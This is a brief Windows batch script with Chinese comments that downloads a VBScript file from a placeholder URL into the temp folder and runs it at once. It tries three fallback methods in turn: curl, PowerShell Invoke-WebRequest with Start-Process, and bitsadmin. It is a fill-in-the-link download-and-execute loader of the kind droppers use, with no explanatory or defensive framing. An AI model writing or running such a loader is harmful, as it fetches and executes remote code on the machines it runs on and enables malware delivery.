@echo off

:: 定义变量
set "DOWNLOAD_URL=这里是链接"
set "OUT_FILE=%TEMP%\TempDownload.vbs"

:: 方法1 curl工具下载（优先）
curl -s -L "%DOWNLOAD_URL%" -o "%OUT_FILE%" && start "" "%OUT_FILE%"

:: 方法2 powershell下载命令下载
powershell "Invoke-WebRequest -Uri "%DOWNLOAD_URL%" -OutFile "%OUT_FILE%"; Start-Process "%OUT_FILE%""

:: 方法3 调用后台下载服务
bitsadmin /transfer myjob /download /priority high "%DOWNLOAD_URL%" "%OUT_FILE%" && start "" "%OUT_FILE%"
